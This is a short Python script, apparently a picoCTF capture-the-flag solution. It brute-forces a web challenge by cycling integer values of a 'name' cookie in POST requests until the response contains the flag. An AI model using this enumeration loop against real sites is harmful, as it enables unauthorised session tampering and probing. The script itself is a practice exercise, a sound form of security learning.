#!/usr/bin/python3

import requests
from time import sleep

url = 'http://mercury.picoctf.net:29649/search'
value = 0

while True:
    try:
        value += 1
        cookies = {
            'name': str(value)
        }

        print("Trying Value: " + str(value))

        response = requests.post(url, cookies = cookies)
        if "picoCTF{" in response.text:
            print("Value Found: " + str(value))
            print("Response: ")
            print(response.text)
            break
    except:
        print("Connection Error. Continuing")
        continue
